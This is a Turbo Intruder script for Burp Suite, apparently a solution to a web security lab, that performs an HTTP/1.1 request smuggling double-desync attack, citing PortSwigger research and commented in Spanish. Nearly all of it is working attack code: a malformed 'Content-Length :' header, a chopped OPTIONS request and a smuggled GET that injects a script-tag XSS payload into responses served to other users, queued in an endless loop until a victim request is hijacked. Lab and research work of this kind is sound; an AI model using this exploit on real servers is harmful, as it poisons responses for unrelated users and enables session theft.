# Refer to https://portswigger.net/research/http1-must-die
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                           concurrentConnections=10,
                           requestsPerConnection=1,
                           engine=Engine.BURP,
                           maxRetriesPerRequest=0,
                           timeout=15
                           )

    host = target.endpoint.split('://')[1].split('/')[0].split(':')[0]

    # 1. ERG: usar un recurso estático, NO /nul
    stage1 = '''POST /resources/css/anything HTTP/1.1
Host: ''' + host + '''
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive
Content-Length : %s

'''

    # 2. AQUÍ va el payload XSS en el User-Agent
    smuggled = '''GET /post?postId=8 HTTP/1.1
User-Agent: a"/><script>alert(1)</script>
Content-Type: application/x-www-form-urlencoded
Content-Length: 5

x=1'''

    # 3. Petición cortada para el double-desync
    stage2_chopped = '''OPTIONS / HTTP/1.1
Content-Length: 123
X: Y'''

    stage2_revealed = '''GET /404 HTTP/1.1
Host: ''' + host + '''
User-Agent: foo
Content-Type: application/x-www-form-urlencoded
Connection: keep-alive

'''

    victim = '''GET / HTTP/1.1
Host: ''' + host + '''
User-Agent: foo

'''

    if '%s' not in stage1:
        raise Exception('Please place %s in the Content-Length header value')

    if not stage1.endswith('\r\n\r\n'):
        raise Exception('Stage1 request must end with a blank line and have no body')

    while True:
        # CRÍTICO: pasar len(stage2_chopped), NO la suma
        engine.queue(stage1, len(stage2_chopped), label='stage1', fixContentLength=False)
        engine.queue(stage2_chopped + stage2_revealed + smuggled, label='stage2')
        engine.queue(victim, label='victim')

def handleResponse(req, interesting):
    table.add(req)

    if req.label == 'victim' and req.status == 302:
        req.engine.cancel()
